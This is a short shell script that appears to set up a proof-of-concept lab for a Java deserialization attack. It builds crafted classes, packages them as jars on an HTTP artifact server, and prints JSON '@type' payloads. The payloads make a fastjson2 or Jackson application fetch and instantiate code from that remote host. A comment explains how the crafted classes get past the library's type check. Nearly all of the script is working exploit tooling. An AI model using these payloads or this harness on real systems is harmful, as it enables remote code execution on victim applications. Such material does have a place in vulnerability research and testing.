#!/bin/sh
set -e
HOST="${ARTIFACT_HOST:-artifact}"
PORT="${ARTIFACT_PORT:-8000}"
mkdir -p /www /build
# Each crafted class's internal name must equal the URL-shaped binary name the target requests,
# and it extends the victim application's declared polymorphic base so that fastjson2's
# assignability check passes and the object is actually instantiated.
java -cp /opt/asm.jar:/opt Gen "jar:http://${HOST}:${PORT}/probe!/POC"   /build/POC.class   Animal
java -cp /opt/asm.jar:/opt Gen "jar:http://${HOST}:${PORT}/probeJ!/POCJ" /build/POCJ.class  JacksonPet
( cd /build && jar cf /www/probe  POC.class )
( cd /build && jar cf /www/probeJ POCJ.class )
echo "[artifact] payloads:"
echo "  seealso : {\"pet\":{\"@type\":\"jar:http:..${HOST}:${PORT}.probe!.POC\"}}"
echo "  jackson : {\"pet\":{\"@type\":\"jar:http:..${HOST}:${PORT}.probeJ!.POCJ\"}}"
exec java -Dport="${PORT}" -cp /opt ArtifactServer
